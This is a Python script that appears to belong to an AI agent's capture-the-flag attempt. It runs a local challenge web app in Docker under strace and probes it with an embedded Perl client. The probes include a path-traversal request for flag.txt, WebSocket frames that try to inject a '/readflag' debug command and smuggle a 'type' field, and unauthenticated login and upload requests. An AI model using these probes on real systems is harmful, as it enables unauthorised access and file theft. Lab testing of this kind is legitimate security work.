#!/usr/bin/env python3
from __future__ import annotations

import json
import os
from pathlib import Path
import shutil
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "unauth_fullstack_syscall_trace"
RUNTIME = OUT / "runtime"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-fulltrace-{os.getpid()}"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
        **kwargs,
    )


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def copy_tree(src: Path, dst: Path) -> None:
    if dst.exists():
        shutil.rmtree(dst)
    shutil.copytree(src, dst)


def write_probe() -> None:
    (OUT / "drive_unauth.pl").write_text(
        r'''use strict;
use warnings;
use IO::Socket::INET;
use IO::Select;

sub esc {
  my ($s) = @_;
  $s = "" unless defined $s;
  $s =~ s/\\/\\\\/g;
  $s =~ s/"/\\"/g;
  $s =~ s/\r/\\r/g;
  $s =~ s/\n/\\n/g;
  $s =~ s/\t/\\t/g;
  $s =~ s/([[:cntrl:]])/sprintf("\\u%04x", ord($1))/eg;
  return $s;
}

sub http_req {
  my ($label, $method, $path, $body, $ctype) = @_;
  my $s = IO::Socket::INET->new(PeerAddr=>"127.0.0.1", PeerPort=>3000, Proto=>"tcp", Timeout=>4);
  if (!$s) { print "{\"label\":\"$label\",\"error\":\"".esc("$!")."\"}\n"; return; }
  $s->autoflush(1);
  $body = "" unless defined $body;
  $ctype ||= "text/plain";
  print $s "$method $path HTTP/1.1\r\nHost: whcms.local\r\nConnection: close\r\nContent-Type: $ctype\r\nContent-Length: ".length($body)."\r\n\r\n$body";
  local $/;
  my $raw = <$s>;
  close $s;
  my ($status) = ($raw =~ /^HTTP\/\S+\s+(\d+)/);
  my $hit = ($raw =~ /(NHNC\{|local-test-flag|readflag|\/flag\.txt)/) ? 1 : 0;
  print "{\"label\":\"$label\",\"status\":\"".esc($status // "")."\",\"len\":".length($raw // "").",\"flag_hit\":$hit}\n";
}

sub read_exact {
  my ($sock, $n) = @_;
  my $buf = "";
  while (length($buf) < $n) {
    my $chunk = "";
    my $r = sysread($sock, $chunk, $n - length($buf));
    return undef unless defined($r) && $r > 0;
    $buf .= $chunk;
  }
  return $buf;
}

sub recv_frame {
  my ($sock, $timeout) = @_;
  my $sel = IO::Select->new($sock);
  return undef unless $sel->can_read($timeout);
  my $h = read_exact($sock, 2);
  return undef unless defined $h;
  my ($b1, $b2) = unpack("CC", $h);
  my $len = $b2 & 0x7f;
  if ($len == 126) {
    my $x = read_exact($sock, 2);
    return undef unless defined $x;
    $len = unpack("n", $x);
  } elsif ($len == 127) {
    return undef;
  }
  my $mask = "";
  if ($b2 & 0x80) {
    $mask = read_exact($sock, 4);
    return undef unless defined $mask;
  }
  my $data = read_exact($sock, $len);
  return undef unless defined $data;
  if (length($mask) == 4) {
    my @m = unpack("C4", $mask);
    my @d = unpack("C*", $data);
    for my $i (0..$#d) { $d[$i] ^= $m[$i % 4]; }
    $data = pack("C*", @d);
  }
  return $data;
}

sub send_frame {
  my ($sock, $text) = @_;
  my $len = length($text);
  my $mask = "Codx";
  my $hdr = $len < 126 ? pack("CC", 0x81, 0x80 | $len) : pack("CCn", 0x81, 0x80 | 126, $len);
  my @m = unpack("C4", $mask);
  my @d = unpack("C*", $text);
  for my $i (0..$#d) { $d[$i] ^= $m[$i % 4]; }
  print $sock $hdr . $mask . pack("C*", @d);
}

sub ws_probe {
  my ($label, $path) = @_;
  my $s = IO::Socket::INET->new(PeerAddr=>"127.0.0.1", PeerPort=>3000, Proto=>"tcp", Timeout=>4);
  if (!$s) { print "{\"label\":\"$label\",\"error\":\"".esc("$!")."\"}\n"; return; }
  $s->autoflush(1);
  print $s "GET $path HTTP/1.1\r\nHost: whcms.local\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
  my $hs = "";
  while ($hs !~ /\r\n\r\n/s) {
    my $chunk = "";
    my $r = sysread($s, $chunk, 1024);
    last unless defined($r) && $r > 0;
    $hs .= $chunk;
  }
  my @recv = ();
  my $r = recv_frame($s, 0.5);
  push @recv, $r if defined $r;
  for my $f (
    '{"type":"message","text":"trace-msg"}',
    '{"type":"process","name":"trace"}',
    '{"type":"debug","cmd":"/readflag","file":"/flag.txt"}',
    '{"note":"aaa "type":"process","name":"trace"}'
  ) {
    send_frame($s, $f);
    my $x = recv_frame($s, 0.5);
    push @recv, $x if defined $x;
  }
  close $s;
  print "{\"label\":\"$label\",\"handshake\":\"".esc(substr($hs, 0, 80))."\",\"recv\":[";
  for my $i (0..$#recv) { print "," if $i; print "\"".esc($recv[$i])."\""; }
  print "]}\n";
}

for my $p ("/", "/post/1", "/post/2", "/login", "/public-key", "/assets/realtime.js", "/flag.txt", "/readflag", "/debug", "/assets/..%2f..%2fflag.txt") {
  http_req("GET $p", "GET", $p, "");
}
http_req("POST /login duplicate", "POST", "/login?username=whale&password=x", "username=reader&password=readerpw", "application/x-www-form-urlencoded");
http_req("POST /upload unauth", "POST", "/upload", "username=whale&name=trace", "application/x-www-form-urlencoded");
ws_probe("WS /ws", "/ws");
ws_probe("WS /ws?debug", "/ws?debug=1&cmd=/readflag&file=/flag.txt");
''',
        encoding="utf-8",
    )


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["config", "run", "data", "logs", "uploads", "trace"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    (OUT / "trace").mkdir(parents=True, exist_ok=True)
    for sub in ["config", "run", "data", "logs"]:
        copy_tree(SRC_RUNTIME / sub, RUNTIME / sub)
    (RUNTIME / "uploads" / "whale").mkdir(parents=True, exist_ok=True)
    write_probe()


def start_container() -> subprocess.Popen[bytes]:
    run(["docker", "rm", "-f", NAME], timeout=20)
    sh = f"""
set -euo pipefail
if ! command -v strace >/dev/null 2>&1; then
  mkdir -p /work/{rel(OUT / 'apt-cache' / 'partial')}
  apt-get update > /work/{rel(OUT / 'apt-get-update.log')} 2>&1
  DEBIAN_FRONTEND=noninteractive apt-get \
    -o Dir::Cache::archives=/work/{rel(OUT / 'apt-cache')} \
    install -y strace > /work/{rel(OUT / 'apt-get-install.log')} 2>&1
fi
cp /work/{rel(INNER)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /run/whcms/whws.sock
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export WS_SOCKET_PATH=/run/whcms/whws.sock
export PKG_NATIVE_CACHE_PATH=/work/{rel(OUT / 'pkg-cache')}
mkdir -p "$PKG_NATIVE_CACHE_PATH"
chmod 0777 "$PKG_NATIVE_CACHE_PATH"
strace -ff -s 256 -o /work/{rel(OUT / 'trace' / 'signer')} -e trace=file,process,network gosu whcms /app/bin/whcms-signer > /work/{rel(OUT / 'signer.stdout')} 2> /work/{rel(OUT / 'signer.stderr')} &
strace -ff -s 256 -o /work/{rel(OUT / 'trace' / 'web')} -e trace=file,process,network gosu whcms /app/bin/whcms-web > /work/{rel(OUT / 'web.stdout')} 2> /work/{rel(OUT / 'web.stderr')} &
gosu whcms /tmp/whws_inner > /work/{rel(OUT / 'whws.stdout')} 2> /work/{rel(OUT / 'whws.stderr')} &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        "127.0.0.1::3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    deadline = time.time() + 40
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited before ready rc={proc.returncode}")
        ready_cmd = (
            "test -S /run/whcms/whws.sock && "
            "perl -MIO::Socket::INET -e '$s=IO::Socket::INET->new(PeerAddr=>\"127.0.0.1\",PeerPort=>3000,Proto=>\"tcp\",Timeout=>1); exit($s?0:1)'"
        )
        ps = run(["docker", "exec", NAME, "bash", "-lc", ready_cmd], timeout=5)
        if ps.returncode == 0:
            return proc
        time.sleep(0.5)
    logs = run(["docker", "logs", NAME], timeout=8)
    (OUT / "docker.logs").write_text(logs.stdout + logs.stderr, encoding="utf-8")
    raise RuntimeError("full stack not ready")


def analyze_traces() -> dict:
    terms = ["readflag", "/flag", "flag.txt", "execve(", "connect(", "sign-token", "uov_private", "signer_secret"]
    contexts = {term: [] for term in terms}
    counts = {term: 0 for term in terms}
    trace_files = sorted((OUT / "trace").glob("*"))
    for fp in trace_files:
        text = fp.read_text(errors="replace")
        for term in terms:
            idx = 0
            while True:
                pos = text.find(term, idx)
                if pos == -1:
                    break
                counts[term] += 1
                if len(contexts[term]) < 40:
                    start = max(0, text.rfind("\n", 0, pos - 1))
                    end = text.find("\n", pos)
                    contexts[term].append({"file": rel(fp), "line": text[start + 1 : end]})
                idx = pos + len(term)
    return {
        "trace_file_count": len(trace_files),
        "term_counts": counts,
        "contexts": contexts,
    }


def main() -> int:
    reset_runtime()
    proc = None
    result: dict = {}
    try:
        proc = start_container()
        got = run(["docker", "exec", NAME, "perl", f"/work/{rel(OUT / 'drive_unauth.pl')}"], timeout=45)
        (OUT / "probe.stdout").write_text(got.stdout, encoding="utf-8")
        (OUT / "probe.stderr").write_text(got.stderr, encoding="utf-8")
        rows = []
        for line in got.stdout.splitlines():
            try:
                rows.append(json.loads(line))
            except json.JSONDecodeError:
                rows.append({"raw": line})
        result["probe_returncode"] = got.returncode
        result["probe_rows"] = rows
        time.sleep(1.0)
        result["trace_analysis"] = analyze_traces()
        for logname in ["web.stdout", "web.stderr", "signer.stdout", "signer.stderr", "whws.stdout", "whws.stderr"]:
            fp = OUT / logname
            if fp.exists():
                result[f"{logname}_tail"] = fp.read_text(errors="replace")[-2000:]
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        if proc and proc.poll() is None:
            proc.kill()
    flag_rows = [row for row in result.get("probe_rows", []) if row.get("flag_hit") or any("NHNC{" in x or "local-test-flag" in x for x in row.get("recv", []))]
    ta = result.get("trace_analysis", {})
    summary = {
        "probe_row_count": len(result.get("probe_rows", [])),
        "flag_rows": flag_rows,
        "trace_file_count": ta.get("trace_file_count", 0),
        "term_counts": ta.get("term_counts", {}),
        "execve_contexts": ta.get("contexts", {}).get("execve(", [])[:20],
        "flag_contexts": ta.get("contexts", {}).get("/flag", [])[:20],
        "readflag_contexts": ta.get("contexts", {}).get("readflag", [])[:20],
        "connect_contexts": ta.get("contexts", {}).get("connect(", [])[:20],
    }
    result["summary"] = summary
    (OUT / "report.json").write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
